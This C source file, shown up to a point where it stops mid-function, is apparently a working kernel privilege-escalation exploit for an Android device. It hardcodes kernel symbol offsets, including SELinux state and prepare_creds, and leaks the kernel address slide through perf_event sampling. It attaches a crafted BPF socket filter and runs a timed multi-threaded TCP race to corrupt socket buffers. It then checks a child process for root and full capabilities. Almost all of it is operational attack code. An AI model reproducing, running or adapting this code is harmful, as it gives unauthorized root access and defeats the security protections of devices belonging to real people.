#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <dirent.h>
#include <elf.h>
#include <linux/filter.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/klog.h>
#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TR "/sys/kernel/tracing"
#define WORK_DEFAULT "/data/local/tmp/ksuwork"
#define KTEXT_LINK_VA        0xffffff8008080000ULL
#define OFF_RCU_GP_KTHREAD   0x000ead90ULL
#define OFF_WORKER_THREAD    0x00066660ULL
#define OFF_PID_MAX          0x024ac340ULL
#define OFF_SELINUX_STATE    0x02caa000ULL
#define OFF_SIG_ENFORCE      0x024bac60ULL
#define OFF_SOCK_RMEM_FREE   0x010f0110ULL
#define OFF_PREPARE_CREDS    0x0006f7f8ULL
#define OFF_PREPARE_CREDS_END 0x0006f960ULL
#define CAP_EFF_OFF          0x38ULL

#define SKB_RB_PARENT_COLOR  0x00
#define SKB_SK               0x18
#define SKB_REFDST           0x58
#define SKB_DESTRUCTOR       0x60
#define SKB_SP               0x68
#define SKB_NFCT             0x70
#define SKB_FCLONE_BYTE      0x8e
#define SKB_HEAD             0xe0
#define SKB_TRUESIZE         0xf0
#define SKB_USERS            0xf4
#define SKB_FCLONE_REF       0xf8
#define SOCK_RMEM_ALLOC_OFF  0x108ULL
#define OFF_OPLUS_CHECK_SITE 0x00027124ULL
#define OPLUS_CHECK_PATCH_DELTA 0x121503f7U

#define SPRAY_LEN            19776UL
#define SPRAY_HDR            3392UL
#define FRAG_PAGE_SZ         16384UL
#define SLOT_STRIDE          512UL
#define SLOT_FAKE_OFF        248UL
#define DG_LEN               SPRAY_LEN

#define MAX_SPRAY_PAIRS      110
#define DG_PER_PAIR          20

#define FULL_GUARD_COUNT     1648U
#define FULL_PRE_GUARD_COUNT 1008U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U

#define LOST_LEN             96U
#define OOO_LEN              64U
#define P_PLEN               1400
#define NLATTR_A_OFF         64
#define NLATTR_TYPE          0x1234

static int g_logfd = -1;
static char g_work[512] = WORK_DEFAULT;
static int g_app_mode = 0;
static int g_status_fd = -1;
static int g_hazard = 0;

static const char *workf(const char *name) {
    static char bufs[6][768];
    static int idx = 0;
    char *b = bufs[idx++ % 6];
    snprintf(b, 768, "%s/%s", g_work, name);
    return b;
}
static void status_report(const char *fmt, ...) {
    if (g_status_fd < 0) return;
    char b[512];
    va_list ap; va_start(ap, fmt);
    int n = vsnprintf(b, sizeof(b) - 1, fmt, ap);
    va_end(ap);
    if (n < 0) return;
    if (n > (int)sizeof(b) - 2) n = (int)sizeof(b) - 2;
    b[n++] = '\n';
    ssize_t w = write(g_status_fd, b, n); (void)w;
}
static uint64_t g_slide = 0;
static uint64_t g_ktext = 0;
static volatile int g_stop = 0;
static int g_keep_fds[32768];
static int g_nkeep = 0;
static int g_port_base = 0;
static unsigned long long g_att_seq = 0;

static void keep_fd(int fd) { if (fd >= 0 && g_nkeep < 32768) g_keep_fds[g_nkeep++] = fd; }

static void logmsg(const char *fmt, ...) {
    char buf[1400];
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    va_list ap;
    va_start(ap, fmt);
    int n = snprintf(buf, sizeof(buf), "[%ld.%03ld] ", (long)ts.tv_sec, ts.tv_nsec / 1000000);
    int m = vsnprintf(buf + n, sizeof(buf) - n - 1, fmt, ap);
    va_end(ap);
    n += m;
    if (n > (int)sizeof(buf) - 2) n = sizeof(buf) - 2;
    buf[n++] = '\n';
    if (g_logfd >= 0) { ssize_t r = write(g_logfd, buf, n); (void)r; fdatasync(g_logfd); }
    ssize_t r = write(1, buf, n); (void)r;
}

static uint64_t now_ns(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}
static uint64_t deadline_ms(unsigned ms) { return now_ns() + (uint64_t)ms * 1000000ULL; }
static void spin_us(unsigned us) {
    uint64_t t0 = now_ns();
    while (now_ns() - t0 < (uint64_t)us * 1000ULL) asm volatile("" ::: "memory");
}
static int pin_cpu(int cpu) {
    cpu_set_t s; CPU_ZERO(&s); CPU_SET(cpu, &s);
    return sched_setaffinity(0, sizeof(s), &s);
}
static int wf(const char *p, const char *s) {
    int fd = open(p, O_WRONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    int r = (int)write(fd, s, strlen(s)); close(fd); return r;
}
static int set_opt(int fd, int lev, int opt, int v) {
    return setsockopt(fd, lev, opt, &v, sizeof(v));
}
static void write_marker(const char *name, const char *content) {
    char p[256];
    snprintf(p, sizeof(p), "%s/%s", g_work, name);
    int fd = open(p, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    if (fd >= 0) { write(fd, content, strlen(content)); close(fd); }
}
static char read_first_char(const char *path) {
    char c = 0;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return 0;
    ssize_t n = read(fd, &c, 1);
    close(fd);
    return n == 1 ? c : 0;
}
static long read_pid_max(void) {
    char b[32]; int fd = open("/proc/sys/kernel/pid_max", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    int n = (int)read(fd, b, sizeof(b)-1); close(fd);
    if (n <= 0) return -1; b[n] = 0;
    return atol(b);
}
static unsigned long long read_status_cap(const char *field) {
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    unsigned long long v = 0;
    size_t fl = strlen(field);
    if (!f) return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, field, fl) && line[fl] == ':') {
            v = strtoull(line + fl + 1, NULL, 16);
            break;
        }
    }
    fclose(f);
    return v;
}
static unsigned long long read_cap_eff(void) { return read_status_cap("CapEff"); }
static int read_proc_uid_field(pid_t pid, int idx) {
    char path[64], line[256];
    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    int out = -1;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Uid:", 4)) {
            unsigned u0=0,u1=0,u2=0,u3=0;
            if (sscanf(line + 4, "%u %u %u %u", &u0,&u1,&u2,&u3) == 4) {
                unsigned arr[4] = {u0,u1,u2,u3};
                out = (int)arr[idx];
            }
            break;
        }
    }
    fclose(f);
    return out;
}
static unsigned long long read_proc_cap_field(pid_t pid, const char *field) {
    char path[64], line[256];
    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    unsigned long long v = 0;
    size_t fl = strlen(field);
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, field, fl) && line[fl] == ':') {
            v = strtoull(line + fl + 1, NULL, 16);
            break;
        }
    }
    fclose(f);
    return v;
}
static pid_t g_root_child = -1;
static int check_child_uid0(void) { return read_proc_uid_field(g_root_child, 0) == 0; }
static int check_child_euid0(void) { return read_proc_uid_field(g_root_child, 1) == 0; }
static int check_child_fsuid0(void) { return read_proc_uid_field(g_root_child, 3) == 0; }
static int check_child_bnd_full(void) {
    return (read_proc_cap_field(g_root_child, "CapBnd") & 0xffffffffULL) == 0xffffffffULL;
}

static void harden_park_process(const char *tag) {
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    setsid();
    int oomw = wf("/proc/self/oom_score_adj", "-1000\n");
    int oomerr = oomw < 0 ? errno : 0;
    int moved = 0, tried = 0;
    FILE *mf = fopen("/proc/mounts", "r");
    if (mf) {
        char line[1024], mnt[512], typ[64], dst[600], pidb[32];
        snprintf(pidb, sizeof(pidb), "%d\n", (int)getpid());
        while (fgets(line, sizeof(line), mf)) {
            mnt[0] = 0; typ[0] = 0;
            if (sscanf(line, "%*s %511s %63s", mnt, typ) != 2) continue;
            if (strcmp(typ, "cgroup") != 0 && strcmp(typ, "cgroup2") != 0) continue;
            snprintf(dst, sizeof(dst), "%s/cgroup.procs", mnt);
            tried++;
            if (wf(dst, pidb) >= 0) moved++;
        }
        fclose(mf);
    }
    logmsg("[*] harden_park(%s): oom_adj wr=%d errno=%d cgroup_procs moved=%d/%d", tag, oomw, oomerr, moved, tried);
}

static void park_forever(const char *why) {
    if (!g_app_mode) harden_park_process("park");
    /* Failure in app mode leaves hazardous sockets parked in this process.
     * Tell the Kotlin side that this boot must be rebooted before any retry;
     * the value is CLOCK_BOOTTIME ms, compared against elapsedRealtime(). */
    if (g_app_mode && strcmp(why, "cph app worker done") != 0) {
        char bid[80] = "unknown";
        FILE *bf = fopen("/proc/sys/kernel/random/boot_id", "r");
        if (bf) {
            if (fgets(bid, sizeof(bid), bf)) {
                bid[strcspn(bid, "\r\n")] = 0;
                if (!bid[0]) snprintf(bid, sizeof(bid), "unknown");
            }
            fclose(bf);
        }
        FILE *f = fopen(workf("need_reboot"), "w");
        if (f) { fprintf(f, "%s\n", bid); fclose(f); }
    }
    logmsg("[*] PARKING forever: %s (kept_fds=%d pid=%d)", why, g_nkeep, getpid());
    if (g_status_fd >= 0) {
        status_report("DONE 1");
        close(g_status_fd);
        g_status_fd = -1;
        if (g_app_mode) close(1);
    }
    for (;;) pause();
}

#define PERF_LEAK_ALIGN 0x200000ULL
#define PERF_LEAK_ROUNDS 12
#define PERF_LEAK_MMAP_PAGES 64

static uint64_t perf_sample_round(int *samples_out) {
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.size = sizeof(pe);
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_IP;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    pe.wakeup_events = 1;
    int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
    if (fd < 0) {
        pe.sample_period = 100000;
        fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
    }
    *samples_out = 0;
    if (fd < 0) return ~(uint64_t)0;
    size_t pg = (size_t)sysconf(_SC_PAGESIZE);
    size_t mmap_size = (size_t)(1 + PERF_LEAK_MMAP_PAGES) * pg;
    void *mmap_buf = mmap(NULL, mmap_size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (mmap_buf == MAP_FAILED) { close(fd); return ~(uint64_t)0; }
    struct perf_event_mmap_page *header = (struct perf_event_mmap_page *)mmap_buf;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (volatile long i = 0; i < 400000; i++) {
        if ((i % 64) == 0) syscall(__NR_sched_yield);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    uint64_t data_tail = header->data_tail;
    uint64_t data_head = header->data_head;
    __sync_synchronize();
    uint64_t data_size = (uint64_t)PERF_LEAK_MMAP_PAGES * (uint64_t)pg;
    uint8_t *base = (uint8_t *)mmap_buf + pg;
    const uint64_t text_off = KTEXT_LINK_VA & (PERF_LEAK_ALIGN - 1);
    const uint64_t mark_lo = text_off + 0x1000ULL;
    const uint64_t mark_hi = text_off + 0x3000ULL;
    uint64_t min_kip = ~(uint64_t)0;
    int n = 0;
    while (data_tail < data_head) {
        struct perf_event_header *ev = (struct perf_event_header *)(base + (data_tail % data_size));
        if (ev->size == 0) break;
        if (data_tail + ev->size > data_head) break;
        if (ev->type == PERF_RECORD_SAMPLE && (ev->misc & PERF_RECORD_MISC_KERNEL)) {
            uint64_t ip = *(uint64_t *)((uint8_t *)ev + sizeof(*ev));
            if (ip >= 0xffffff8000000000ULL) {
                uint64_t off = ip & (PERF_LEAK_ALIGN - 1);
                if (off >= mark_lo && off <= mark_hi && ip < min_kip) min_kip = ip;
                n++;
            }
        }
        data_tail += ev->size;
    }
    header->data_tail = data_tail;
    munmap(mmap_buf, mmap_size);
    close(fd);
    *samples_out = n;
    return min_kip;
}

static uint64_t leak_slide(void) {
    uint64_t text_off = KTEXT_LINK_VA & (PERF_LEAK_ALIGN - 1);
    struct { uint64_t slot; int hits; uint64_t min; } cand[8];
    int nc = 0;
    uint64_t min_any = ~(uint64_t)0;
    int total = 0;
    for (int round = 0; round < PERF_LEAK_ROUNDS; round++) {
        int n = 0;
        uint64_t m = perf_sample_round(&n);
        total += n;
        if (m == ~(uint64_t)0) { logmsg("[-] perf round=%d collected nothing", round); continue; }
        if (m < min_any) min_any = m;
        if (m < 0xffffff8000000000ULL) continue;
        uint64_t slot_off = m & (PERF_LEAK_ALIGN - 1);
        if (slot_off < text_off + 0x1000ULL || slot_off > text_off + 0x3000ULL) {
            logmsg("[-] perf round=%d samples=%d min_kip=%#llx slot_off=%#llx outside window",
                   round, n, (unsigned long long)m, (unsigned long long)slot_off);
            continue;
        }
        uint64_t slot = m & ~(PERF_LEAK_ALIGN - 1);
        int idx = -1;
        for (int i = 0; i < nc; i++) if (cand[i].slot == slot) { idx = i; break; }
        if (idx < 0) {
            if (nc == 8) continue;
            idx = nc++;
            cand[idx].slot = slot; cand[idx].hits = 0; cand[idx].min = ~(uint64_t)0;
        }
        cand[idx].hits++;
        if (m < cand[idx].min) cand[idx].min = m;
        logmsg("[*] perf round=%d samples=%d round_min=%#llx slot=%#llx hits=%d",
               round, n, (unsigned long long)m, (unsigned long long)slot, cand[idx].hits);
        int best = -1;
        for (int i = 0; i < nc; i++)
            if (best < 0 || cand[i].hits > cand[best].hits ||
                (cand[i].hits == cand[best].hits && cand[i].min < cand[best].min)) best = i;
        if (best >= 0 && cand[best].hits >= 2) break;
    }
    if (total == 0 || nc == 0) { logmsg("[-] perf slide leak failed total=%d", total); return 0; }
    int best = -1;
    for (int i = 0; i < nc; i++)
        if (best < 0 || cand[i].hits > cand[best].hits ||
            (cand[i].hits == cand[best].hits && cand[i].min < cand[best].min)) best = i;
    if (best < 0 || cand[best].hits < 2) { logmsg("[-] perf slide no slot confirmed twice"); return 0; }
    uint64_t text_base = cand[best].slot + text_off;
    if (text_base < 0xffffff8000000000ULL || text_base >= 0xffffffc000000000ULL ||
        (text_base & (PERF_LEAK_ALIGN - 1)) != text_off) {
        logmsg("[-] perf slide range check failed text_base=%#llx", (unsigned long long)text_base);
        return 0;
    }
    uint64_t slide = text_base - KTEXT_LINK_VA;
    if (slide >= 0x3000000000ULL || (slide & (PERF_LEAK_ALIGN - 1)) != 0) {
        logmsg("[-] perf slide alignment check failed slide=%#llx", (unsigned long long)slide);
        return 0;
    }
    logmsg("[+] perf slide=%#llx text=%#llx hits=%d", (unsigned long long)slide,
           (unsigned long long)text_base, cand[best].hits);
    return slide;
}

static int build_filter(struct sock_filter *p, int n_units) {
    int i = 0;
    p[i++] = (struct sock_filter){BPF_LD | BPF_B | BPF_ABS, 0, 0, 12};
    p[i++] = (struct sock_filter){BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4};
    p[i++] = (struct sock_filter){BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2};
    p[i++] = (struct sock_filter){BPF_MISC | BPF_TAX, 0, 0, 0};
    p[i++] = (struct sock_filter){BPF_LD | BPF_W | BPF_LEN, 0, 0, 0};
    p[i++] = (struct sock_filter){BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0};
    p[i++] = (struct sock_filter){BPF_RET | BPF_K, 0, 0, 0xffffffffU};
    p[i++] = (struct sock_filter){BPF_LD | BPF_B | BPF_IND, 0, 0, 0};
    p[i++] = (struct sock_filter){BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 'P'};
    int ja_idx = i;
    p[i++] = (struct sock_filter){BPF_JMP | BPF_JA, 0, 0, 0};
    p[i++] = (struct sock_filter){BPF_LD | BPF_W | BPF_IMM, 0, 0, (uint32_t)NLATTR_TYPE};
    p[i++] = (struct sock_filter){BPF_MISC | BPF_TAX, 0, 0, 0};
    for (int k = 0; k < n_units; k++) {
        p[i++] = (struct sock_filter){BPF_LD | BPF_W | BPF_IMM, 0, 0, NLATTR_A_OFF};
        p[i++] = (struct sock_filter){BPF_LD | BPF_W | BPF_ABS, 0, 0, SKF_AD_OFF + SKF_AD_NLATTR};
    }
    p[i++] = (struct sock_filter){BPF_RET | BPF_K, 0, 0, 0xffffffffU};
    int classifier = i;
    p[ja_idx] = (struct sock_filter){BPF_JMP | BPF_JA, 0, 0, (uint32_t)(classifier - ja_idx - 1)};
    p[i++] = (struct sock_filter){BPF_JMP | BPF_JEQ | BPF_K, 0, 1, 'L'};
    p[i++] = (struct sock_filter){BPF_RET | BPF_K, 0, 0, 0};
    p[i++] = (struct sock_filter){BPF_RET | BPF_K, 0, 0, 0xffffffffU};
    return i;
}

static int make_victim(const struct sock_filter *prog, int nins, uint16_t port, struct sockaddr_in6 *bound) {
    struct sockaddr_in6 a = { .sin6_family = AF_INET6, .sin6_addr = IN6ADDR_ANY_INIT, .sin6_port = htons(port) };
    socklen_t al = sizeof(a);
    int fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0) return -1;
    if (set_opt(fd, SOL_SOCKET, SO_REUSEADDR, 1) || set_opt(fd, IPPROTO_IPV6, IPV6_V6ONLY, 0) ||
        set_opt(fd, IPPROTO_TCP, TCP_NODELAY, 1) || set_opt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, 1) ||
        set_opt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, 65000) || bind(fd, (struct sockaddr *)&a, sizeof(a)) || listen(fd, 16)) {
        close(fd); return -1;
    }
    struct sock_fprog fp = { .len = (unsigned short)nins, .filter = (struct sock_filter *)prog };
    if (setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &fp, sizeof(fp))) { close(fd); return -2; }
    if (getsockname(fd, (struct sockaddr *)&a, &al)) { close(fd); return -1; }
    a.sin6_addr = in6addr_loopback;
    *bound = a;
    return fd;
}

static int make_q(uint16_t port, struct sockaddr_in6 *bound) {
    struct sockaddr_in6 a = { .sin6_family = AF_INET6, .sin6_addr = IN6ADDR_LOOPBACK_INIT, .sin6_port = htons(port) };
    socklen_t al = sizeof(a);
    int fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0) return -1;
    if (set_opt(fd, SOL_SOCKET, SO_REUSEADDR, 1) || set_opt(fd, IPPROTO_TCP, TCP_NODELAY, 1) ||
        set_opt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, 65000) || bind(fd, (struct sockaddr *)&a, sizeof(a))) {
        close(fd); return -1;
    }
    if (getsockname(fd, (struct sockaddr *)&a, &al)) { close(fd); return -1; }
    a.sin6_addr = in6addr_loopback;
    *bound = a;
    return fd;
}

static int send_exact(int fd, const void *buf, size_t len) {
    size_t off = 0;
    while (off < len) {
        ssize_t n = send(fd, (const char *)buf + off, len - off, MSG_NOSIGNAL);
        if (n < 0 && errno == EINTR) continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) { poll(&(struct pollfd){fd, POLLOUT, 0}, 1, 200); continue; }
        if (n <= 0) return errno ? errno : EPIPE;
        off += (size_t)n;
    }
    return 0;
}

static int connect_until(int fd, const struct sockaddr *addr, socklen_t alen, uint64_t deadline_ns) {
    unsigned att = 0;
    for (;;) {
        int r = connect(fd, addr, alen);
        if (r == 0 || (r < 0 && errno == EISCONN)) return 0;
        if (r < 0 && errno != EINPROGRESS && errno != EALREADY && errno != EINTR) return errno;
        if (now_ns() >= deadline_ns || ++att >= 128U) break;
        asm volatile("" ::: "memory");
    }
    for (;;) {
        if (now_ns() >= deadline_ns) return ETIMEDOUT;
        struct pollfd p = { .fd = fd, .events = POLLOUT, .revents = 0 };
        int r = poll(&p, 1, 50);
        if (r < 0) { if (errno == EINTR) continue; return errno; }
        if (r == 0) { if (now_ns() >= deadline_ns) return ETIMEDOUT; continue; }
        int err = 0; socklen_t el = sizeof(err);
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &el)) return errno;
        return err;
    }
}

struct old_arg {
    atomic_int ready, go, cancel, armed, done, err;
    uint16_t port; int cpu; int fd;
    uint64_t t_armed_ns, t_done_ns;
};

struct lane_arg {
    atomic_int ready, go, cancel, done;
    int fd; int cpu; int sender; struct sockaddr_in6 dest;
    uint64_t start_ns, deadline_ns, connected_ns;
    int final_error;
    ssize_t early_l, early_v, late_l, late_v;
    int l_done, v_done, l_before_v, peer_inflight_at_v, peer_inflight_sampled;
    uint64_t v_send_ns;
};

static void *old_thread(void *o) {
    struct old_arg *a = o;
    if (pin_cpu(a->cpu)) goto fail;
    struct sockaddr_in6 addr = { .sin6_family = AF_INET6, .sin6_addr = IN6ADDR_LOOPBACK_INIT, .sin6_port = htons(a->port) };
    int fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    a->fd = fd;
    if (fd < 0) goto fail;
    set_opt(fd, IPPROTO_TCP, TCP_NODELAY, 1);
    if (connect_until(fd, (struct sockaddr *)&addr, sizeof(addr), deadline_ms(1000))) goto fail;
    atomic_store(&a->ready, 1);
    while (!atomic_load(&a->go)) {
        if (atomic_load(&a->cancel) || g_stop) goto fail;
        asm volatile("" ::: "memory");
    }
    if (atomic_load(&a->cancel)) goto fail;
    unsigned char pb[P_PLEN];
    memset(pb, 0, sizeof(pb));
    pb[0] = 'P';
    for (int off = 4; off + 4 <= P_PLEN; off += 4) pb[off] = 4;

    a->t_armed_ns = now_ns();
    atomic_store(&a->armed, 1);
    int se = send_exact(fd, pb, sizeof(pb));
    a->t_done_ns = now_ns();
    if (se) a->err = se;
    atomic_store(&a->done, 1);
    return NULL;
fail:
    a->err = EIO;
    a->t_done_ns = now_ns();
    atomic_store(&a->ready, 1); atomic_store(&a->armed, 1); atomic_store(&a->done, 1);
    return NULL;
}

static int lane_connect_until(int fd, const struct sockaddr *addr, socklen_t alen, uint64_t deadline_ns) {
    unsigned fast = 0;
    for (;;) {
        int r = connect(fd, addr, alen);
        if (r == 0 || (r < 0 && errno == EISCONN)) return 0;
        if (r < 0 && errno != EINPROGRESS && errno != EALREADY && errno != EINTR) return errno;
        if (now_ns() >= deadline_ns || fast >= 128) break;
        fast++;
        asm volatile("" ::: "memory");
    }
    for (;;) {
        if (now_ns() >= deadline_ns) return ETIMEDOUT;
        struct pollfd p = { .fd = fd, .events = POLLOUT, .revents = 0 };
        int r = poll(&p, 1, 50);
        if (r < 0) { if (errno == EINTR) continue; return errno; }
        if (r == 0) { if (now_ns() >= deadline_ns) return ETIMEDOUT; continue; }
        int err = 0; socklen_t el = sizeof(err);
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &el)) return errno;
        return err;
    }
}

static struct old_arg *g_cur_old;

static void sample_v(struct lane_arg *l, ssize_t sent, int early) {
    uint64_t t = now_ns();
    if (early) l->early_v = sent; else l->late_v = sent;
    if (sent != (ssize_t)OOO_LEN) return;
    l->v_send_ns = t;
    l->v_done = 1;
    l->l_before_v = l->l_done;
    l->peer_inflight_at_v = (atomic_load(&g_cur_old->done) == 0);
    l->peer_inflight_sampled = 1;
}

static void *lane_thread(void *o) {
    struct lane_arg *l = o;
    unsigned char lost[LOST_LEN], ooo[OOO_LEN];
    memset(lost, 'L', sizeof(lost)); memset(ooo, 'V', sizeof(ooo));
    l->final_error = pin_cpu(l->cpu);
    if (l->final_error) goto out;
    atomic_store(&l->ready, 1);
    while (!atomic_load(&l->go)) {
        if (atomic_load(&l->cancel) || g_stop) { l->final_error = ECANCELED; goto out; }
        asm volatile("" ::: "memory");
    }
    if (atomic_load(&l->cancel)) { l->final_error = ECANCELED; goto out; }
    while (now_ns() < l->start_ns) asm volatile("" ::: "memory");
    int r = connect(l->fd, (struct sockaddr *)&l->dest, sizeof(l->dest));
    int saved = r == 0 ? 0 : errno;
    if (r != 0 && saved != EINPROGRESS && saved != EALREADY && saved != EINTR && saved != EISCONN) {
        l->final_error = saved; goto out;
    }
    if (l->sender) {
        l->early_l = send(l->fd, lost, sizeof(lost), MSG_DONTWAIT | MSG_NOSIGNAL);
        l->l_done = (l->early_l == (ssize_t)sizeof(lost));
        sample_v(l, send(l->fd, ooo, sizeof(ooo), MSG_DONTWAIT | MSG_NOSIGNAL), 1);
    }
    l->final_error = lane_connect_until(l->fd, (struct sockaddr *)&l->dest, sizeof(l->dest), l->deadline_ns);
    if (l->final_error != 0) goto out;
    l->connected_ns = now_ns();
    if (l->sender && !l->l_done) {
        l->late_l = send(l->fd, lost, sizeof(lost), MSG_DONTWAIT | MSG_NOSIGNAL);
        l->l_done = (l->late_l == (ssize_t)sizeof(lost));
    }
    if (l->sender && l->l_done && !l->v_done) {
        sample_v(l, send(l->fd, ooo, sizeof(ooo), MSG_DONTWAIT | MSG_NOSIGNAL), 0);
    }
    if (l->sender && (!l->l_done || !l->v_done)) l->final_error = errno ? errno : EIO;
out:
    atomic_store(&l->ready, 1);
    atomic_store(&l->done, 1);
    return NULL;
}

struct race_res {
    int victim_fd, q_fd, old_fd, morphed, connected, pre_gate, root_gate;
    unsigned rmb, blb, rma, bla;
    int oob_before, pinflight, v_done, l_before_v;
    long long m_off_us, v_off_us, od_off_us;
};

static int run_dual_race(const struct sock_filter *prog, int nins, uint16_t vp, uint16_t qp,
                         unsigned delay_us, uint64_t lead_ns,
                         int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
                         struct race_res *out) {
    memset(out, 0, sizeof(*out));
    out->victim_fd = -1; out->q_fd = -1; out->old_fd = -1;
    struct sockaddr_in6 vaddr, qaddr;
    if (pin_cpu(morph_cpu)) return -1;
    int victim_fd = make_victim(prog, nins, vp, &vaddr);
    if (victim_fd < 0) return -1;
    int q_fd = make_q(qp, &qaddr);
    if (q_fd < 0) { keep_fd(victim_fd); out->victim_fd = victim_fd; return -2; }

    struct old_arg old;
    memset(&old, 0, sizeof(old));
    old.port = vp; old.cpu = old_cpu; old.fd = -1;
    g_cur_old = &old;

    struct lane_arg vl, ql;
    memset(&vl, 0, sizeof(vl)); memset(&ql, 0, sizeof(ql));
    vl.fd = victim_fd; vl.cpu = v_cpu; vl.sender = 0; vl.dest = qaddr;
    ql.fd = q_fd; ql.cpu = q_cpu; ql.sender = 1; ql.dest = vaddr;
    vl.early_l = vl.early_v = vl.late_l = vl.late_v = -1;
    ql.early_l = ql.early_v = ql.late_l = ql.late_v = -1;

    pthread_t t_v, t_q, t_old;
    pthread_create(&t_v, NULL, lane_thread, &vl);
    pthread_create(&t_q, NULL, lane_thread, &ql);
    uint64_t dl = deadline_ms(1000);
    while ((!atomic_load(&vl.ready) || !atomic_load(&ql.ready)) && now_ns() < dl) asm volatile("" ::: "memory");
    pthread_create(&t_old, NULL, old_thread, &old);
    dl = deadline_ms(1500);
    while (!atomic_load(&old.ready) && now_ns() < dl) asm volatile("" ::: "memory");

    if (atomic_load(&old.err)) {
        atomic_store(&vl.go, 1); atomic_store(&ql.go, 1);
        atomic_store(&old.cancel, 1);
        pthread_join(t_v, NULL); pthread_join(t_q, NULL); pthread_join(t_old, NULL);
        keep_fd(victim_fd); keep_fd(q_fd); if (old.fd >= 0) keep_fd(old.fd);
        out->victim_fd = victim_fd; out->q_fd = q_fd; out->old_fd = old.fd;
        return -3;
    }
    atomic_store(&old.go, 1);
    dl = deadline_ms(1500);
    while (!atomic_load(&old.armed) && now_ns() < dl) asm volatile("" ::: "memory");
    spin_us(delay_us);
    struct sockaddr unspec = { .sa_family = AF_UNSPEC };
    connect(victim_fd, &unspec, sizeof(unspec));
    uint64_t t_morph_done = now_ns();
    out->morphed = 1;
    out->m_off_us = (long long)((t_morph_done - old.t_armed_ns) / 1000ULL);

    uint64_t start = now_ns() + lead_ns;
    vl.start_ns = start; ql.start_ns = start;
    vl.deadline_ns = start + 500000000ULL; ql.deadline_ns = start + 500000000ULL;
    atomic_store(&vl.go, 1); atomic_store(&ql.go, 1);
    dl = deadline_ms(700);
    while ((!atomic_load(&vl.done) || !atomic_load(&ql.done)) && now_ns() < dl) { asm volatile("" ::: "memory"); }
    atomic_store(&vl.cancel, 1); atomic_store(&ql.cancel, 1);
    pthread_join(t_v, NULL);
    pthread_join(t_q, NULL);

    out->q_fd = q_fd; out->victim_fd = victim_fd; out->old_fd = old.fd;
    uint32_t mem[12]; socklen_t ml = sizeof(mem);
    memset(mem, 0, sizeof(mem));
    if (getsockopt(victim_fd, SOL_SOCKET, SO_MEMINFO, mem, &ml) == 0) {
        out->rmb = mem[0]; out->blb = mem[7];
    }
    unsigned char pkbuf[256];
    errno = 0;
    ssize_t pk = recv(victim_fd, pkbuf, sizeof(pkbuf), MSG_PEEK | MSG_DONTWAIT);
    int perr = pk < 0 ? errno : 0;
    out->oob_before = (out->rmb > 0 && pk < 0 && perr == EAGAIN) ? 1 : 0;

    out->v_done = ql.v_done;
    out->pinflight = ql.peer_inflight_at_v;
    out->l_before_v = ql.l_before_v;
